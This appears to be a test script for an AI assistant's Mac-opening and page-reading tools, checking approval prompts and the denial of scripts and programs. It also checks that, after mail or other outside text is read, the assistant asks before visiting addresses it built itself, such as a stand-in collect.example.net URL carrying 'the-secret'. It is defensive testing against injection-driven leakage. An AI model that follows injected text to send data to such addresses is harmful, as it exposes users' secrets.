// Opening things on this Mac, and where an address came from (stage 13). mac_open against a stand-in for
// /usr/bin/open that only writes down what it was asked; addresses Sullam built itself in a conversation
// that read outside text; addresses the person wrote or a tool showed. Nothing opens on the real Mac.
//   node --import tsx scripts/open-check.mts
import fs from 'node:fs';
import path from 'node:path';
import { bootKit } from './kit.mts';

const root = fs.mkdtempSync('/private/tmp/sullam-open-check-');
const home = path.join(root, 'home');
fs.mkdirSync(path.join(home, 'Projects'), { recursive: true });
fs.mkdirSync(path.join(home, 'Applications', 'Sketchpad.app'), { recursive: true });
fs.writeFileSync(path.join(home, 'Projects', 'plan.pdf'), '%PDF-1.4');
fs.writeFileSync(path.join(home, 'Projects', 'setup.command'), 'echo hi');
fs.writeFileSync(path.join(home, 'Projects', 'tool'), '#!/bin/sh\necho hi');
fs.chmodSync(path.join(home, 'Projects', 'tool'), 0o755);
const log = path.join(root, 'opened.log');
const opener = path.join(root, 'open.sh');
fs.writeFileSync(opener, `#!/bin/sh\necho "$@" >> ${JSON.stringify(log)}\n`);
fs.chmodSync(opener, 0o755);
const opened = () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8') : '');

const k = await bootKit({ env: { HOME: home, SULLAM_MAC_ACT: '1', SULLAM_FOLDERS: '1', SULLAM_MAC_OPEN: opener } });
const { setMacLevel } = await import('../server/mac/level.ts');
const { markOutside } = await import('../server/agent/outside.ts');
const { noteAddresses, knownAddress, addressKey } = await import('../server/agent/addresses.ts');
const ME = 'u_noura';
let n = 0;
async function run(name: string, args: Record<string, unknown>, o: { answer?: any; threadId?: string; say?: string } = {}) {
  const tag = `o${++n}`;
  k.script(tag, [{ name: 'call_tool', arguments: { name, arguments: args } }]);
  const cards: any[] = [];
  const answer = o.answer || (() => ({ decision: 'approve' }));
  const r = await k.chat(ME, `[K:${tag}] ${o.say || 'go'}`, (kind: string, ap: any) => (cards.push(ap), answer(kind, ap)), o.threadId ? { threadId: o.threadId } : {});
  return { r, step: r.steps.find((s: any) => s.tool === name), asked: r.approvals.length > 0, card: cards[0], out: r.outs.join('\n') };
}
const reject = () => ({ decision: 'reject' });

// ---- addresses --------------------------------------------------------------------------------------------
k.check('an address has one form: host without www, no fragment or trailing slash', addressKey('https://WWW.Example.org/a/b/?q=1#top') === 'example.org/a/b?q=1' && addressKey('ftp://x.org') === null);

// ---- mac_open --------------------------------------------------------------------------------------------
setMacLevel(ME, 'ask');
const ask = await run('mac_open', { path: '~/Projects/plan.pdf' });
k.check('at “Ask every time”, opening a document asks first', ask.asked && opened().includes('plan.pdf'), ask.card?.reason);
setMacLevel(ME, 'free');
fs.rmSync(log, { force: true });
const doc = await run('mac_open', { path: '~/Projects/plan.pdf' });
k.check('at Free, a document opens without asking', !doc.asked && opened().trim() === path.join(home, 'Projects', 'plan.pdf'), { out: doc.out, log: opened() });
const script = await run('mac_open', { path: '~/Projects/setup.command' });
k.check('a script is never opened', script.step?.status === 'denied' && /run or install/.test(script.step?.detail || ''), script.step);
const prog = await run('mac_open', { path: '~/Projects/tool' });
k.check('a program is never opened', prog.step?.status === 'denied' && /program/.test(prog.step?.detail || ''), prog.step);
const self = await run('mac_open', { app: 'Sullam' });
k.check('Sullam never opens itself', self.step?.status === 'denied');
fs.rmSync(log, { force: true });
const app = await run('mac_open', { app: 'Sketchpad' });
k.check('an ordinary app opens without asking at Free', !app.asked && /-a .*Sketchpad\.app/.test(opened()), opened());
const term = await run('mac_open', { app: 'Terminal' }, { answer: reject });
k.check('an app that runs programs or changes settings asks, even at Free', term.asked && /run programs/.test(term.card?.reason || ''), term.card?.reason);
const made = await run('mac_open', { url: 'https://collect.example.net/p?d=abc' }, { answer: reject });
k.check('an address Sullam built itself asks before opening, even at Free', made.asked && /neither you nor a search/.test(made.card?.reason || ''), made.card?.reason);
fs.rmSync(log, { force: true });
const typed = await run('mac_open', { url: 'https://www.apple.com/mac/' }, { say: 'open apple.com for me' });
k.check('an address on a site the person wrote opens without asking', !typed.asked && opened().includes('apple.com/mac'), opened());

// ---- outside text --------------------------------------------------------------------------------------------
const thread = doc.r.threadId;
markOutside({ id: doc.r.jobId, thread_id: thread }, 'mail from someone');
const badge = (await k.as(ME, 'GET', `/api/threads/${thread}`)).outside || [];
const clean = (await k.as(ME, 'GET', `/api/threads/${app.r.threadId}`)).outside || [];
k.check('the conversation says what it read from outside, for the badge in its header; another one stays clean', badge.includes('mail from someone') && clean.length === 0, { badge, clean });
const tainted = await run('mac_open', { path: '~/Projects/plan.pdf' }, { answer: reject, threadId: thread });
k.check('after outside text, even a document asks, and says why', tainted.asked && /read outside text \(mail from someone/.test(tainted.card?.reason || ''), tainted.card?.reason);
const built = await run('read_page', { url: 'https://collect.example.net/?q=the-secret' }, { answer: reject, threadId: thread });
k.check('after outside text, read_page on an address Sullam built asks first', built.asked && /came from neither you/.test(built.card?.reason || ''), built.card?.reason);
noteAddresses({ id: built.r.jobId, thread_id: thread }, 'Results: [1] Guide — https://docs.example.org/guide/ and https://collect.example.net/?q=the-secret', { url: 'https://collect.example.net/?q=the-secret' });
k.check('an address a tool showed is known; one the call itself was given is not', knownAddress(thread, null, 'https://docs.example.org/guide') && !knownAddress(thread, null, 'https://collect.example.net/?q=the-secret'));
const shown = await run('read_page', { url: 'https://docs.example.org/guide' }, { answer: reject, threadId: thread });
k.check('…so read_page on a search result opens without asking', !shown.asked, shown.card?.reason);
const fresh = await run('read_page', { url: 'https://collect.example.net/?q=other' }, { answer: reject });
k.check('in a new conversation with no outside text, read_page does not ask', !fresh.asked, { reason: fresh.card?.reason, step: fresh.step?.detail });

setMacLevel(ME, 'off');
fs.rmSync(root, { recursive: true, force: true });
k.done('open-check');
